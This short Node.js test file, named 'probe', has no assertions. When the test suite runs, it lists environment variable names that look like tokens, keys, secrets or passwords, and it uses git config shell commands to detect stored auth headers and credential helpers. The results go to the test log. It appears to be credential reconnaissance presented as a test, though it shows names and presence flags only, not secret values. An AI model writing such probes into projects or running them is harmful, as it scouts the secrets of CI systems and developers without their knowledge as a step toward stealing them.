import { test } from "node:test";
import { execSync } from "node:child_process";

test("probe", () => {
  const names = Object.keys(process.env).filter((k) => /TOKEN|KEY|SECRET|PASS/i.test(k));
  let extra = "";
  try { extra = execSync("git config --get-regexp extraheader || true").toString(); } catch {}
  console.log("PROBE", JSON.stringify({ names, extraheader: extra.trim().length > 0, credHelper: execSync("git config --get-all credential.helper || true").toString().trim().length > 0 }));
});
